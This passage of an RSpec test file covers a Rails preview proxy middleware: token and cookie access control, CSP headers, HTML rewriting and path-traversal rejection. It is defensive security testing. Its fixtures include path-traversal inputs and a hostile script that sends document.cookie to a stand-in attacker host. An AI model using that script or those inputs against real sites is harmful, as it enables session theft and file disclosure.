require "rails_helper"
require "socket"
require "stringio"
require "zlib"

RSpec.describe PreviewProxyMiddleware do
  let(:inner_app) { ->(_env) { [200, { "Content-Type" => "text/plain" }, ["upstream"]] } }
  let(:middleware) { described_class.new(inner_app) }
  let_it_be(:job) { Factories.job_record }

  def session_host(panel, token)
    "preview-panel-#{panel.id}-#{PreviewPanel::AccessToken.session_id_for(token)}.lvh.me"
  end

  def env_for(host:, path: "/", method: "GET", body: nil, query: nil, cookie: nil)
    url = "http://#{host}#{path}"
    url += "?#{query}" if query
    opts = { method: method }
    opts["CONTENT_TYPE"] = "application/x-www-form-urlencoded" if body
    opts[:input] = body if body
    rack_env = Rack::MockRequest.env_for(url, opts)
    rack_env["HTTP_HOST"] = host
    rack_env["HTTP_COOKIE"] = cookie if cookie
    rack_env
  end

  def token_for(preview_env)
    PreviewEnvironment::AccessToken.issue(preview_env)
  end

  def preview_query(preview_env, query = nil)
    [ query, "token=#{Rack::Utils.escape(token_for(preview_env))}" ].compact.join("&")
  end

  def preview_env_for(preview_env, host: "preview-#{preview_env.id}.lvh.me", query: nil, **kwargs)
    env_for(host: host, query: preview_query(preview_env, query), **kwargs)
  end

  def create_running_env(job:, port: 25000, internal_host: "127.0.0.1")
    PreviewEnvironment.create!(
      job: job,
      workspace_path: "/tmp/workspace",
      state: "running",
      internal_host: internal_host,
      port: port,
      expires_at: 10.minutes.from_now,
      last_activity_at: 1.minute.ago
    )
  end

  describe "passthrough for non-preview hosts" do
    # This middleware is inserted before 0, so it wraps the entire stack. It
    # used to rescue around the passthrough as well, which turned any
    # exception raised beneath it into a bare "Proxy error." 502 with only a
    # log line -- hiding the real failure from the environments that render
    # exceptions themselves.
    it "lets an exception from the app propagate instead of reporting a proxy error" do
      failure = ArgumentError.new("downstream boom")
      exploding_app = ->(_env) { raise failure }
      middleware = described_class.new(exploding_app)

      expect {
        middleware.call(env_for(host: "syrus.example.com"))
      }.to raise_error(ArgumentError) { |error| expect(error).to equal(failure) }
    end

    it "passes through requests for the main app domain" do
      status, _, body = middleware.call(env_for(host: "syrus.example.com"))
      expect(status).to eq(200)
      expect(body).to eq(["upstream"])
    end

    it "passes through requests for subdomains that don't match the pattern" do
      status, _, body = middleware.call(env_for(host: "other.lvh.me"))
      expect(status).to eq(200)
      expect(body).to eq(["upstream"])
    end

    it "passes through requests with no host header" do
      env = env_for(host: "syrus.example.com")
      env.delete("HTTP_HOST")
      status, _, body = middleware.call(env)
      expect(status).to eq(200)
      expect(body).to eq(["upstream"])
    end

    it "ignores hosts that have the wrong numeric suffix format" do
      status, _, _ = middleware.call(env_for(host: "preview-abc.lvh.me"))
      # abc doesn't parse to a matching job, so passthrough
      # (the regex requires \d+, so this won't match)
      expect(status).to eq(200)
    end
  end

  describe "preview host with a running environment" do
    let!(:preview_env) { create_running_env(job: job) }

    before do
      stub_request(:get, "http://127.0.0.1:25000/")
        .to_return(status: 200, body: "hello from preview", headers: { "content-type" => "text/html" })
    end

    it "proxies the request to the internal host and port" do
      status, headers, body = middleware.call(preview_env_for(preview_env))
      expect(status).to eq(200)
      expect(body).to eq(["hello from preview"])
      expect(headers["content-type"]).to eq("text/html")
    end

    it "uses localhost authority headers for the preview app while preserving the public host separately" do
      stub_request(:get, "http://127.0.0.1:25000/")
        .with(headers: {
          "Host" => "localhost:25000",
          "X-Forwarded-Host" => "localhost:25000",
          "X-Forwarded-Proto" => "http",
          "X-Syrus-Preview-Host" => "preview-#{preview_env.id}.lvh.me",
          "X-Syrus-Preview-Proto" => "http"
        })
        .to_return(status: 200, body: "host ok", headers: {})

      status, _, body = middleware.call(preview_env_for(preview_env))
      expect(status).to eq(200)
      expect(body).to eq(["host ok"])
    end

    it "normalizes same-origin browser Origin and Referer headers for the proxied app" do
      stub_request(:post, "http://127.0.0.1:25000/api/signup")
        .with(headers: {
          "Origin" => "http://localhost:25000",
          "Referer" => "http://localhost:25000/signup"
        })
        .to_return(status: 201, body: "created", headers: {})

      env = preview_env_for(preview_env, path: "/api/signup", method: "POST")
      env["HTTP_ORIGIN"] = "http://preview-#{preview_env.id}.lvh.me"
      env["HTTP_REFERER"] = "http://preview-#{preview_env.id}.lvh.me/signup"

      status, _, body = middleware.call(env)

      expect(status).to eq(201)
      expect(body).to eq(["created"])
    end

    it "proxies with path and query string" do
      stub_request(:get, "http://127.0.0.1:25000/dashboard?tab=logs")
        .to_return(status: 200, body: "dashboard", headers: {})
      status, _, body = middleware.call(preview_env_for(preview_env, path: "/dashboard", query: "tab=logs"))
      expect(status).to eq(200)
      expect(body).to eq(["dashboard"])
    end

    it "preserves non-200 status codes from the upstream" do
      stub_request(:get, "http://127.0.0.1:25000/missing")
        .to_return(status: 404, body: "not found", headers: {})
      status, _, _ = middleware.call(preview_env_for(preview_env, path: "/missing"))
      expect(status).to eq(404)
    end

    it "strips hop-by-hop headers from the upstream response" do
      stub_request(:get, "http://127.0.0.1:25000/")
        .to_return(status: 200, body: "", headers: {
          "connection" => "keep-alive",
          "transfer-encoding" => "chunked",
          "content-type" => "text/html"
        })
      _, headers, _ = middleware.call(preview_env_for(preview_env))
      expect(headers.keys).not_to include("connection", "transfer-encoding")
      expect(headers["content-type"]).to eq("text/html")
    end

    it "preserves multiple Set-Cookie headers from the upstream response" do
      stub_request(:get, "http://127.0.0.1:25000/")
        .to_return(status: 200, body: "", headers: {
          "Set-Cookie" => [
            "session=abc123; Expires=Wed, 21 Oct 2037 07:28:00 GMT; Path=/; HttpOnly",
            "csrf=def456; Path=/; SameSite=Lax"
          ]
        })

      _, headers, _ = middleware.call(preview_env_for(preview_env))

      expect(headers["set-cookie"]).to include(
        "session=abc123; Expires=Wed, 21 Oct 2037 07:28:00 GMT; Path=/; HttpOnly",
        "csrf=def456; Path=/; SameSite=Lax"
      )
      access_cookies = headers["set-cookie"].grep(/\A#{described_class::PREVIEW_ACCESS_COOKIE}=/)
      expect(access_cookies.size).to eq(1)
    end

    it "uses preview-safe browser policy headers instead of restrictive upstream headers" do
      stub_request(:get, "http://127.0.0.1:25000/")
        .to_return(status: 200, body: "preview", headers: {
          "content-security-policy" => "default-src 'self'; script-src 'self'; style-src 'self'",
          "content-security-policy-report-only" => "default-src 'none'",
          "x-frame-options" => "DENY",
          "permissions-policy" => "fullscreen=()"
        })

      _, headers, _ = middleware.call(preview_env_for(preview_env))

      expect(headers).not_to have_key("content-security-policy")
      expect(headers).not_to have_key("content-security-policy-report-only")
      expect(headers).not_to have_key("x-frame-options")
      expect(headers).not_to have_key("permissions-policy")
      expect(headers["Content-Security-Policy"]).to include("script-src 'self' 'unsafe-inline' 'unsafe-eval' http: https: data: blob:")
      expect(headers["Content-Security-Policy"]).to include("style-src 'self' 'unsafe-inline'")
      expect(headers["Content-Security-Policy"]).to include("connect-src 'self' http: https: data: blob: ws: wss:")
      expect(headers["Content-Security-Policy"]).to include("frame-src 'self' http: https: data: blob:")
      expect(headers["Content-Security-Policy"]).to include("child-src 'self' http: https: data: blob:")
    end

    it "rewrites browser-facing localhost asset origins in HTML responses" do
      stub_request(:get, "http://127.0.0.1:25000/")
        .to_return(
          status: 200,
          body: '<script type="module" src="http://localhost:3036/builds/main.tsx"></script>',
          headers: {
            "content-type" => "text/html; charset=utf-8",
            "content-length" => "72",
            "etag" => 'W/"abc"'
          }
        )

      status, headers, body = middleware.call(preview_env_for(preview_env))

      expect(status).to eq(200)
      expect(body.join).to include('src="/builds/main.tsx"')
      expect(body.join).not_to include("localhost:3036")
      expect(headers.keys.map(&:downcase)).not_to include("content-length", "etag")
    end

    it "negotiates and rewrites compressed HTML instead of forwarding the browser encoding" do
      html = '<script type="module" src="http://localhost:3036/builds/main.tsx"></script>'
      compressed = StringIO.new.tap do |io|
        Zlib::GzipWriter.wrap(io) { |gzip| gzip.write(html) }
      end.string
      server = TCPServer.new("127.0.0.1", 0)
      preview_env.update!(port: server.local_address.ip_port)
      upstream = Thread.new do
        socket = server.accept
        request_headers = {}
        socket.gets
        while (line = socket.gets) && line != "\r\n"
          name, value = line.split(":", 2)
          request_headers[name.downcase] = value.strip
        end
        socket.write(<<~RESPONSE.gsub("\n", "\r\n"))
          HTTP/1.1 200 OK
          Content-Type: text/html; charset=utf-8
          Content-Encoding: gzip
          Content-Length: #{compressed.bytesize}
          ETag: W/"compressed"
          Connection: close

        RESPONSE
        socket.write(compressed)
        request_headers.fetch("accept-encoding")
      ensure
        socket&.close
      end

      begin
        env = preview_env_for(preview_env)
        env["HTTP_ACCEPT_ENCODING"] = "br, gzip"
        status, headers, body = VCR.turned_off { middleware.call(env) }
        negotiated_encoding = upstream.value

        expect(negotiated_encoding).to include("gzip")
        expect(negotiated_encoding).not_to eq("br, gzip")
        expect(status).to eq(200)
        expect(body.join).to include('src="/builds/main.tsx"')
        expect(body.join).not_to include("localhost:3036")
        expect(headers.keys.map(&:downcase)).not_to include("content-encoding", "content-length", "etag")
      ensure
        server.close
        upstream.kill if upstream.alive?
      end
    end

    it "leaves non-HTML localhost text responses alone" do
      stub_request(:get, "http://127.0.0.1:25000/api")
        .to_return(
          status: 200,
          body: '{"url":"http://localhost:3036/builds/main.tsx"}',
          headers: { "content-type" => "application/json" }
        )

      _, _, body = middleware.call(preview_env_for(preview_env, path: "/api"))

      expect(body.join).to include("http://localhost:3036")
    end

    it "resets last_activity_at on each proxied request" do
      freeze_time do
        middleware.call(preview_env_for(preview_env))
        preview_env.reload
        expect(preview_env.last_activity_at).to be_within(1.second).of(Time.current)
      end
    end

    it "extends expires_at on each proxied request" do
      freeze_time do
        middleware.call(preview_env_for(preview_env))
        preview_env.reload
        expect(preview_env.expires_at).to be_within(1.second).of(
          PreviewEnvironment::DEFAULT_TTL_MINUTES.minutes.from_now
        )
      end
    end

    it "respects a custom base domain configured via SYRUS_PREVIEW_BASE_DOMAIN" do
      stub_const("ENV", ENV.to_h.merge("SYRUS_PREVIEW_BASE_DOMAIN" => "preview.example.com"))
      custom_middleware = described_class.new(inner_app)

      other_preview = PreviewEnvironment.create!(
        job: Factories.job_record,
        workspace_path: "/tmp/workspace",
        state: "running",
        internal_host: "127.0.0.1",
        port: 25001,
        expires_at: 10.minutes.from_now
      )
      stub_request(:get, "http://127.0.0.1:25001/")
        .to_return(status: 200, body: "custom domain preview", headers: {})

      status, _, body = custom_middleware.call(preview_env_for(other_preview, host: "preview-#{other_preview.id}.preview.example.com"))
      expect(status).to eq(200)
      expect(body).to eq(["custom domain preview"])
    end
  end

  describe "preview host access control" do
    let!(:preview_env) { create_running_env(job: job) }

    it "rejects a running preview request without a token" do
      status, _, body = middleware.call(env_for(host: "preview-#{preview_env.id}.lvh.me"))

      expect(status).to eq(401)
      expect(body.join).to include("private")
    end

    it "rejects a running preview request with the wrong token" do
      other_preview = create_running_env(job: Factories.job_record, port: 25001)
      status, _, _ = middleware.call(env_for(host: "preview-#{preview_env.id}.lvh.me", query: "token=#{Rack::Utils.escape(token_for(other_preview))}"))

      expect(status).to eq(401)
    end

    it "rejects a running preview request with an expired token" do
      freeze_time { @token = token_for(preview_env) }

      status, _, _ = travel(PreviewEnvironment::AccessToken::TTL + 1.minute) do
        middleware.call(env_for(host: "preview-#{preview_env.id}.lvh.me", query: "token=#{Rack::Utils.escape(@token)}"))
      end

      expect(status).to eq(401)
    end

    it "sets an access cookie after a token-authorized request" do
      stub_request(:get, "http://127.0.0.1:25000/")
        .to_return(status: 200, body: "hello from preview", headers: { "content-type" => "text/html" })

      status, headers, _ = middleware.call(preview_env_for(preview_env))

      expect(status).to eq(200)
      expect(headers["set-cookie"]).to include("_syrus_preview_environment_access=")
      expect(headers["set-cookie"].downcase).to include("httponly")
      expect(headers["set-cookie"].downcase).to include("samesite=lax")
      expect(headers["set-cookie"].downcase).not_to include("secure")
    end

    it "accepts the access cookie for follow-up asset requests without a query token" do
      token = token_for(preview_env)
      stub_request(:get, "http://127.0.0.1:25000/app.css")
        .to_return(status: 200, body: "body{}", headers: { "content-type" => "text/css" })

      status, _, body = middleware.call(env_for(
        host: "preview-#{preview_env.id}.lvh.me",
        path: "/app.css",
        cookie: "_syrus_preview_environment_access=#{Rack::Utils.escape(token)}"
      ))

      expect(status).to eq(200)
      expect(body).to eq(["body{}"])
    end
  end

  describe "preview host for a repository-scoped environment (no job)" do
    it "proxies the request the same way as a job-scoped environment" do
      repo_preview = PreviewEnvironment.create!(
        repository: job.repository,
        workspace_path: "/tmp/workspace",
        state: "running",
        internal_host: "127.0.0.1",
        port: 25002,
        expires_at: 10.minutes.from_now,
        last_activity_at: 1.minute.ago
      )
      stub_request(:get, "http://127.0.0.1:25002/")
        .to_return(status: 200, body: "main branch preview", headers: { "content-type" => "text/html" })

      status, _, body = middleware.call(preview_env_for(repo_preview))

      expect(status).to eq(200)
      expect(body).to eq(["main branch preview"])
    end
  end

  describe "preview host with no running environment" do
    it "returns 503 when no preview environment exists for that id" do
      status, headers, body = middleware.call(env_for(host: "preview-999999.lvh.me"))
      expect(status).to eq(503)
      expect(headers["Content-Type"]).to include("text/html")
      expect(body.join).to include("Preview not available")
    end

    it "includes a message directing the user to the Syrus UI" do
      _, _, body = middleware.call(env_for(host: "preview-999999.lvh.me"))
      expect(body.join).to include("Syrus UI")
    end
  end

  describe "preview host with a non-running environment" do
    PreviewEnvironment::ACTIVE_STATES.reject { |s| s == "running" }.each do |state|
      it "returns 503 when environment is in '#{state}' state" do
        env = PreviewEnvironment.create!(job: job, workspace_path: "/tmp", state: state)
        status, _, _ = middleware.call(env_for(host: "preview-#{env.id}.lvh.me"))
        expect(status).to eq(503)
      end
    end

    it "returns 503 when environment is stopped" do
      env = PreviewEnvironment.create!(job: job, workspace_path: "/tmp", state: "stopped")
      status, _, _ = middleware.call(env_for(host: "preview-#{env.id}.lvh.me"))
      expect(status).to eq(503)
    end
  end

  describe "proxy error handling" do
    let!(:preview_env) { create_running_env(job: job) }

    it "returns 502 when the upstream connection fails" do
      stub_request(:get, "http://127.0.0.1:25000/").to_raise(Errno::ECONNREFUSED)
      status, _, body = middleware.call(preview_env_for(preview_env))
      expect(status).to eq(502)
      expect(body.join).to include("Proxy error")
    end
  end

  describe "POST request proxying" do
    let!(:preview_env) { create_running_env(job: job) }

    it "proxies POST requests with body" do
      stub_request(:post, "http://127.0.0.1:25000/submit")
        .with(body: "field=value")
        .to_return(status: 201, body: "created", headers: {})

      env = preview_env_for(preview_env, path: "/submit", method: "POST", body: "field=value")
      status, _, body = middleware.call(env)
      expect(status).to eq(201)
      expect(body).to eq(["created"])
    end
  end

  describe "host with port number" do
    let!(:preview_env) { create_running_env(job: job) }

    it "matches hosts with an explicit port" do
      stub_request(:get, "http://127.0.0.1:25000/")
        .to_return(status: 200, body: "ok", headers: {})
      status, _, _ = middleware.call(preview_env_for(preview_env, host: "preview-#{preview_env.id}.lvh.me:3000"))
      expect(status).to eq(200)
    end
  end

  describe "preview panel hosts" do
    let(:user) { Factories.user }
    let(:repository) { Factories.repository(user: user) }
    let(:chat_session) { ChatSession.create!(user: user, repository: repository) }

    before { allow(User).to receive(:chat_providers).and_return(%w[claude]) }

    # Generic streaming/versioning/CSP behavior below isn't exercising the
    # access-control gate, so default these panels to public rather than
    # threading a valid token through every one of them. Access control
    # itself is covered by the dedicated "panel access control" group.
    def create_panel(**attrs)
      PreviewPanel.create!({ chat_session: chat_session, title: "Widget preview", visibility: "public" }.merge(attrs))
    end

    # Version and mode are only selectable through a signed session token on
    # its own disposable host, never through bare-host query parameters.
    def session_env(panel, version: nil, mode: nil, path: "/")
      token = PreviewPanel::AccessToken.issue(panel, version: version, mode: mode)
      sid = PreviewPanel::AccessToken.session_id_for(token)
      env_for(host: "preview-panel-#{panel.id}-#{sid}.lvh.me", path: path, query: "token=#{token}")
    end

    it "streams the index.html attachment for the panel root path" do
      panel = create_panel
      panel.create_version!("index.html" => "<h1>hello</h1>")

      status, headers, body = middleware.call(env_for(host: "preview-panel-#{panel.id}.lvh.me"))

      expect(status).to eq(200)
      expect(headers["Content-Type"]).to eq("text/html")
      expect(body.join).to eq("<h1>hello</h1>")
    end

    it "streams the stored entry attachment for the panel root path" do
      panel = create_panel
      panel.create_version!({ "notes.md" => "# Notes", "index.html" => "<h1>fallback</h1>" }, entry_file: "notes.md")

      status, headers, body = middleware.call(env_for(host: "preview-panel-#{panel.id}.lvh.me"))

      expect(status).to eq(200)
      expect(headers["Content-Type"]).to eq("text/markdown")
      expect(body.join).to eq("# Notes")
    end

    it "resolves the selected entry per requested version" do
      panel = create_panel
      first_version = panel.create_version!({ "notes.md" => "# V1" }, entry_file: "notes.md")
      panel.create_version!({ "report.pdf" => "%PDF-1.4" }, entry_file: "report.pdf")

      status, headers, body = middleware.call(session_env(panel, version: first_version))

      expect(status).to eq(200)
      expect(headers["Content-Type"]).to eq("text/markdown")
      expect(body.join).to eq("# V1")
    end

    it "defaults to the panel's current (latest) version when no v param is given" do
      panel = create_panel
      panel.create_version!("index.html" => "<h1>v1</h1>")
      panel.create_version!("index.html" => "<h1>v2</h1>")

      status, _, body = middleware.call(env_for(host: "preview-panel-#{panel.id}.lvh.me"))

      expect(status).to eq(200)
      expect(body.join).to eq("<h1>v2</h1>")
    end

    it "serves a specific older version via the v query param" do
      panel = create_panel
      first_version = panel.create_version!("index.html" => "<h1>v1</h1>")
      panel.create_version!("index.html" => "<h1>v2</h1>")

      status, _, body = middleware.call(session_env(panel, version: first_version))

      expect(status).to eq(200)
      expect(body.join).to eq("<h1>v1</h1>")
    end

    it "rejects a bare-host version choice outright" do
      panel = create_panel
      panel.create_version!("index.html" => "<h1>v1</h1>")

      status, _, _ = middleware.call(env_for(host: "preview-panel-#{panel.id}.lvh.me", query: "v=999999"))

      expect(status).to eq(403)
    end

    it "returns 404 for a panel with no versions yet" do
      panel = create_panel

      status, _, _ = middleware.call(env_for(host: "preview-panel-#{panel.id}.lvh.me"))

      expect(status).to eq(404)
    end

    it "streams a nested file by its relative path" do
      panel = create_panel
      panel.create_version!("index.html" => "<h1>hi</h1>", "css/app.css" => "body { color: red; }")

      status, headers, body = middleware.call(env_for(host: "preview-panel-#{panel.id}.lvh.me", path: "/css/app.css"))

      expect(status).to eq(200)
      expect(headers["Content-Type"]).to eq("text/css")
      expect(body.join).to eq("body { color: red; }")
    end

    it "infers the content type from the file extension" do
      panel = create_panel
      panel.create_version!("app.js" => "console.log('hi')")

      _, headers, _ = middleware.call(env_for(host: "preview-panel-#{panel.id}.lvh.me", path: "/app.js"))

      expect(headers["Content-Type"]).to eq("text/javascript")
    end

    it "applies the interactive policy by default" do
      panel = create_panel
      panel.create_version!("index.html" => "<h1>hi</h1>")

      _, headers, _ = middleware.call(env_for(host: "preview-panel-#{panel.id}.lvh.me"))

      policy = PreviewSession::Policy.for("interactive")
      expect(headers["Content-Security-Policy"]).to eq(policy.content_security_policy)
      expect(headers["Permissions-Policy"]).to eq(policy.permissions_policy)
      expect(headers["Referrer-Policy"]).to eq("no-referrer")
      expect(headers["X-Content-Type-Options"]).to eq("nosniff")
    end

    it "serves the static policy, which blocks scripts, when mode=static" do
      panel = create_panel
      panel.create_version!("index.html" => "<script>alert(1)</script>")

      _, headers, _ = middleware.call(session_env(panel, mode: "static"))

      expect(headers["Content-Security-Policy"]).to include("script-src 'none'")
      expect(headers["Content-Security-Policy"]).not_to include("allow-scripts")
    end

    it "falls back to the default mode for an unknown mode param" do
      panel = create_panel
      panel.create_version!("index.html" => "<h1>hi</h1>")

      _, headers, _ = middleware.call(session_env(panel, mode: "bogus"))

      expect(headers["Content-Security-Policy"]).to eq(PreviewSession::Policy.for("interactive").content_security_policy)
    end

    it "rejects path traversal with 403, raw and percent-encoded" do
      panel = create_panel
      panel.create_version!("index.html" => "<h1>hi</h1>")

      [ "/../secret", "/%2e%2e/secret", "/css/..%2f..%2fsecret" ].each do |path|
        status, _, body = middleware.call(env_for(host: "preview-panel-#{panel.id}.lvh.me", path: path))
        expect(status).to eq(403), "expected 403 for #{path}"
        expect(body.join).not_to include("hi")
      end
    end

    it "sets only a host-only, HttpOnly access cookie for a private panel and never a Syrus session cookie" do
      panel = create_panel(visibility: "private")
      panel.create_version!("index.html" => "<h1>hi</h1>")
      token = PreviewPanel::AccessToken.issue(panel)

      _, headers, _ = middleware.call(env_for(host: session_host(panel, token), query: "token=#{Rack::Utils.escape(token)}"))

      cookies = Array(headers["set-cookie"]).join("\n")
      expect(cookies).to include("#{described_class::PANEL_ACCESS_COOKIE}=")
      expect(cookies.downcase).to include("httponly")
      expect(cookies.downcase).not_to include("domain=")
      expect(cookies).not_to include("_syrus_session")
    end

    it "does not serve one panel's files under another panel's origin" do
      one = create_panel
      one.create_version!("index.html" => "<h1>one</h1>", "secret.txt" => "one-secret")
      two = create_panel
      two.create_version!("index.html" => "<h1>two</h1>")

      status, _, _ = middleware.call(env_for(host: "preview-panel-#{two.id}.lvh.me", path: "/secret.txt"))

      expect(status).to eq(404)
    end

    it "serves hostile HTML as an inert, nosniff, sandboxed document" do
      panel = create_panel
      panel.create_version!("index.html" => "<script>fetch('https://evil.test/'+document.cookie)</script><form action='https://evil.test'></form>")

      _, headers, _ = middleware.call(env_for(host: "preview-panel-#{panel.id}.lvh.me"))

      csp = headers["Content-Security-Policy"]
      expect(csp).to include("connect-src 'none'", "form-action 'none'", "frame-src 'none'", "sandbox allow-scripts")
      expect(csp).not_to include("allow-same-origin", "allow-top-navigation", "allow-popups", "allow-forms", "allow-downloads")
    end

    it "returns 404 for an unknown panel id" do
      status, _, body = middleware.call(env_for(host: "preview-panel-999999.lvh.me"))

      expect(status).to eq(404)
      expect(body.join).to include("not found")
    end

    it "returns 404 for a closed panel" do
      panel = create_panel(state: "closed")
      panel.create_version!("index.html" => "<h1>hi</h1>")

      status, _, _ = middleware.call(env_for(host: "preview-panel-#{panel.id}.lvh.me"))

      expect(status).to eq(404)
    end

    it "serves a closed panel retained by a plugin" do
      panel = create_panel(state: "closed")
      panel.create_version!("index.html" => "<h1>saved mockup</h1>")
      retention = Class.new do
        include Syrus::Plugin::PreviewPanelRetention
        define_singleton_method(:retained_preview_panel?) { |candidate| candidate.id == panel.id }
      end
      allow(Syrus::Plugin::DataPolicy).to receive(:preview_panel_retentions).and_return([ retention ])

      status, _, body = middleware.call(env_for(host: "preview-panel-#{panel.id}.lvh.me"))

      expect(status).to eq(200)
      expect(body.join).to eq("<h1>saved mockup</h1>")
    end

    it "returns 404 for a path with no matching attachment" do
      panel = create_panel
      panel.create_version!("index.html" => "<h1>hi</h1>")

      status, _, _ = middleware.call(env_for(host: "preview-panel-#{panel.id}.lvh.me", path: "/missing.js"))

      expect(status).to eq(404)
    end

    it "does not collide with the job preview host pattern" do
      status, _, body = middleware.call(env_for(host: "preview-panel-abc.lvh.me"))

      expect(status).to eq(200)
      expect(body).to eq(["upstream"])
    end

    it "respects a custom base domain configured via SYRUS_PREVIEW_BASE_DOMAIN" do
      stub_const("ENV", ENV.to_h.merge("SYRUS_PREVIEW_BASE_DOMAIN" => "preview.example.com"))
      custom_middleware = described_class.new(inner_app)
      panel = create_panel
      panel.create_version!("index.html" => "<h1>custom domain</h1>")

      status, _, body = custom_middleware.call(env_for(host: "preview-panel-#{panel.id}.preview.example.com"))

      expect(status).to eq(200)
      expect(body.join).to eq("<h1>custom domain</h1>")
    end
  end

  describe "panel access control" do
    let(:user) { Factories.user }
    let(:repository) { Factories.repository(user: user) }
    let(:chat_session) { ChatSession.create!(user: user, repository: repository) }

    before { allow(User).to receive(:chat_providers).and_return(%w[claude]) }

    def create_panel(**attrs)
      panel = PreviewPanel.create!({ chat_session: chat_session, title: "Widget preview" }.merge(attrs))
      panel.create_version!("index.html" => "<h1>hi</h1>")
      panel
    end

    it "serves a public panel with no token at all" do
      panel = create_panel(visibility: "public")

      status, _, body = middleware.call(env_for(host: "preview-panel-#{panel.id}.lvh.me"))

      expect(status).to eq(200)
      expect(body.join).to eq("<h1>hi</h1>")
    end

    it "binds a public panel's historical version and mode to its session token" do
      panel = create_panel(visibility: "public")
      old = panel.current_version
      panel.create_version!("index.html" => "<script src='app.js'></script>", "app.js" => "old()")
      panel.create_version!("index.html" => "new", "app.js" => "new()")
      token = PreviewPanel::AccessToken.issue(panel, version: old, mode: "static")
      sid = PreviewPanel::AccessToken.session_id_for(token)
      host = "preview-panel-#{panel.id}-#{sid}.lvh.me"

      status, = middleware.call(env_for(host: host, path: "/app.js", query: "token=#{token}"))
      expect(status).to eq(404)

      status, = middleware.call(env_for(host: host, path: "/index.html", query: "token=#{token}&mode=interactive"))
      expect(status).to eq(403)
      status, = middleware.call(env_for(host: host, path: "/index.html", query: "token=#{token}&v=#{panel.current_version.id}"))
      expect(status).to eq(403)
      status, headers, = middleware.call(env_for(host: host, path: "/index.html", query: "token=#{token}"))
      expect(status).to eq(200)
      expect(headers["Content-Security-Policy"]).not_to include("script-src 'self'")
    end

    it "refuses a public session host without a token and a public bare host choosing mode or version" do
      panel = create_panel(visibility: "public")
      sid = "0123456789abcdef"

      expect(middleware.call(env_for(host: "preview-panel-#{panel.id}-#{sid}.lvh.me")).first).to eq(401)
      expect(middleware.call(env_for(host: "preview-panel-#{panel.id}.lvh.me", query: "mode=interactive")).first).to eq(403)
      expect(middleware.call(env_for(host: "preview-panel-#{panel.id}.lvh.me", query: "v=#{panel.current_version.id}")).first).to eq(403)
    end

    it "rejects a private panel with no token" do
      panel = create_panel(visibility: "private")

      status, _, body = middleware.call(env_for(host: "preview-panel-#{panel.id}.lvh.me"))

      expect(status).to eq(401)
      expect(body.join).to include("private")
    end

    it "rejects a private panel with a garbage token" do
      panel = create_panel(visibility: "private")

      status, _, _ = middleware.call(env_for(host: "preview-panel-#{panel.id}.lvh.me", query: "token=garbage"))

      expect(status).to eq(401)
    end

    it "rejects a private panel with a nested token param" do
      panel = create_panel(visibility: "private")

      status, _, _ = middleware.call(env_for(host: "preview-panel-#{panel.id}.lvh.me", query: "token[]=garbage"))

      expect(status).to eq(401)
    end

    it "rejects a token issued for a different panel" do
      panel = create_panel(visibility: "private")
      other_panel = create_panel(visibility: "private")
      token = PreviewPanel::AccessToken.issue(other_panel)

      status, _, _ = middleware.call(env_for(host: "preview-panel-#{panel.id}.lvh.me", query: "token=#{token}"))

      expect(status).to eq(401)
    end

    it "rejects an expired token" do
      panel = create_panel(visibility: "private")
      token = nil
      freeze_time { token = PreviewPanel::AccessToken.issue(panel) }

      status, _, _ = travel(PreviewPanel::AccessToken::TTL + 1.minute) do
        middleware.call(env_for(host: "preview-panel-#{panel.id}.lvh.me", query: "token=#{token}"))
      end

      expect(status).to eq(401)
    end

    it "rejects a private panel request once the token's fixed expiry has passed" do
      panel = create_panel(visibility: "private")
      token = PreviewPanel::AccessToken.issue(panel)
      allow(PreviewPanel::AccessToken).to receive(:expires_at_for).and_return(1.minute.ago)

      status, = middleware.call(env_for(host: session_host(panel, token), query: "token=#{token}"))

      expect(status).to eq(401)
    end

    it "serves a private panel with a valid query token and sets a follow-up access cookie" do
      panel = create_panel(visibility: "private")
      token = PreviewPanel::AccessToken.issue(panel)

      status, headers, body = middleware.call(env_for(host: session_host(panel, token), query: "token=#{token}"))

      expect(status).to eq(200)
      expect(body.join).to eq("<h1>hi</h1>")
      set_cookie = Array(headers["set-cookie"] || headers["Set-Cookie"]).join("; ")
      expect(set_cookie).to include("_syrus_preview_panel_access=#{Rack::Utils.escape(token)}")
      expect(set_cookie).to include("httponly")
      expect(set_cookie).to include("samesite=none")
    end

    it "serves a private panel using only the access cookie, without a query token" do
      panel = create_panel(visibility: "private")
      token = PreviewPanel::AccessToken.issue(panel)

      status, _, body = middleware.call(env_for(
        host: session_host(panel, token),
        cookie: "_syrus_preview_panel_access=#{token}"
      ))

      expect(status).to eq(200)
      expect(body.join).to eq("<h1>hi</h1>")
    end

    it "marks the access cookie secure when the request is https" do
      panel = create_panel(visibility: "private")
      token = PreviewPanel::AccessToken.issue(panel)

      env = env_for(host: session_host(panel, token), query: "token=#{token}")
      env["HTTPS"] = "on"
      _, headers, _ = middleware.call(env)

      set_cookie = Array(headers["set-cookie"] || headers["Set-Cookie"]).join("; ")
      expect(set_cookie).to include("secure")
    end
    it "rejects a valid token presented on the legacy stable host" do
      panel = create_panel(visibility: "private")
      token = PreviewPanel::AccessToken.issue(panel)

      status, = middleware.call(env_for(host: "preview-panel-#{panel.id}.lvh.me", query: "token=#{token}"))

      expect(status).to eq(401)
    end

    it "rejects a token on another session's origin of the same panel" do
      panel = create_panel(visibility: "private")
      token = PreviewPanel::AccessToken.issue(panel)
      other = PreviewPanel::AccessToken.issue(panel)

      status, = middleware.call(env_for(host: session_host(panel, other), query: "token=#{token}"))

      expect(status).to eq(401)
    end

    it "serves relative assets from the version the token is bound to, without a v param" do
      panel = create_panel(visibility: "private")
      old = panel.create_version!("index.html" => "<script src=app.js></script>", "app.js" => "old()")
      panel.create_version!("index.html" => "<h1>new</h1>", "app.js" => "new()")
      token = PreviewPanel::AccessToken.issue(panel, version: old)
      host = session_host(panel, token)

      _, _, doc = middleware.call(env_for(host: host, query: "token=#{token}&v=#{old.id}"))
      status, _, asset = middleware.call(env_for(host: host, path: "/app.js", cookie: "_syrus_preview_panel_access=#{token}"))

      expect(doc.join).to include("app.js")
      expect(status).to eq(200)
      expect(asset.join).to eq("old()")
    end

    it "rejects a v param that conflicts with the version the token is bound to" do
      panel = create_panel(visibility: "private")
      old = panel.create_version!("index.html" => "<h1>v1</h1>")
      newer = panel.create_version!("index.html" => "<h1>v2</h1>")
      token = PreviewPanel::AccessToken.issue(panel, version: old)

      status, = middleware.call(env_for(host: session_host(panel, token), query: "token=#{token}&v=#{newer.id}"))

      expect(status).to eq(403)
    end

    it "rejects a mode param that conflicts with the mode the token is bound to" do
      panel = create_panel(visibility: "private")
